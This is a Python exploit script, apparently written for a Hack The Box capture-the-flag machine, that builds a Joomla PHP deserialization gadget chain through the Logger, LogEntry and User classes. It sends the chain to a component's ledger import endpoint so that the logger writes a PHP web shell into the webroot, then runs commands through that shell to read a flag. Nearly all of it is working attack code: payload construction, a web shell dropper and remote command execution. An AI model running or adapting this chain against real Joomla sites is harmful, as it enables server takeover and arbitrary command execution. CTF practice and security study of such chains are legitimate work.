#!/usr/bin/env python3
import argparse
import re
import sys
from urllib.parse import urljoin

import requests


LOGGER = r"Joomla\CMS\Log\Logger\FormattedtextLogger"
LOG_ENTRY = r"Joomla\CMS\Log\LogEntry"
USER = r"Joomla\CMS\User\User"


def s(value: str) -> str:
    return f's:{len(value.encode())}:"{value}";'


def prop(name: str) -> str:
    return "\x00*\x00" + name


def build_payload(shell_path: str, php_code: str) -> str:
    """Build Joomla POP payload.

    Logger::$defer is serialized as NULL, then User::$guest references it (R:7).
    Logger::__wakeup sees false and permits unserialization. User::__wakeup later
    changes guest to 1, which flips Logger::$defer through the reference. The
    deferred entries array is also shared with User::$groups (R:8), so the
    logger destructor writes our LogEntry to shell_path.
    """
    entry = (
        f'O:{len(LOG_ENTRY)}:"{LOG_ENTRY}":4:{{'
        + s("date") + s("1234567890")
        + s("time") + s("t")
        + s("message") + s(php_code)
        + s("priority") + "i:64;"  # Joomla\CMS\Log\Log::INFO
        + "}"
    )

    logger = (
        f'O:{len(LOGGER)}:"{LOGGER}":6:{{'
        + s(prop("format")) + s("{MESSAGE}")
        + s(prop("fields")) + 'a:1:{i:0;' + s("MESSAGE") + '}'
        + s(prop("path")) + s(shell_path)
        + s(prop("defer")) + 'N;'
        + s(prop("deferredEntries")) + 'a:1:{i:0;' + entry + '}'
        + s(prop("options")) + 'a:1:{' + s("text_file_no_php") + 'b:1;}'
        + "}"
    )

    user = (
        f'O:{len(USER)}:"{USER}":4:{{'
        + s("id") + 'N;'
        + s("sendEmail") + 'N;'
        + s("guest") + 'R:7;'
        + s("groups") + 'R:8;'
        + "}"
    )

    return 'a:2:{i:0;' + logger + 'i:1;' + user + '}'


def main() -> int:
    ap = argparse.ArgumentParser(description="Exploit HTB Provisioneds Joomla gatehouse unserialize bug")
    ap.add_argument("--target", required=True, help="Base URL, e.g. http://host:port/")
    ap.add_argument("--shell", default="p.php", help="Web shell filename to write in Joomla webroot")
    ap.add_argument("--cmd", default="/readflag", help="Command to run through the written web shell")
    ap.add_argument("--proxy", help="Optional HTTP proxy, e.g. http://127.0.0.1:8080")
    args = ap.parse_args()

    base = args.target.rstrip("/") + "/"
    shell_name = args.shell.lstrip("/")
    shell_path = "/var/www/html/" + shell_name
    php_code = '<?php system($_GET["x"]??"/readflag"); ?>'
    ledger = build_payload(shell_path, php_code)

    proxies = {"http": args.proxy, "https": args.proxy} if args.proxy else None
    sess = requests.Session()

    import_url = urljoin(base, "administrator/index.php?option=com_provision&view=dispatch&task=ledger.import")
    shell_url = urljoin(base, shell_name)

    print(f"[*] Import URL: {import_url}")
    print(f"[*] Shell URL:  {shell_url}?x={args.cmd}")
    print(f"[*] Writing {shell_path} via ledger unserialize payload ({len(ledger)} bytes)")

    r = sess.post(import_url, data={"ledger": ledger}, proxies=proxies, timeout=20, allow_redirects=False)
    print(f"[*] Import response: HTTP {r.status_code}")

    r = sess.get(shell_url, params={"x": args.cmd}, proxies=proxies, timeout=20)
    print(f"[*] Shell response: HTTP {r.status_code}")
    print(r.text.strip())

    m = re.search(r"(?:MPTC|HTB|picoCTF|flag)\{[^}\r\n]+\}", r.text)
    if m:
        print(f"[+] FLAG: {m.group(0)}")
        return 0

    print("[-] Flag pattern not found; verify that this is the Provisioneds target and not another challenge.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
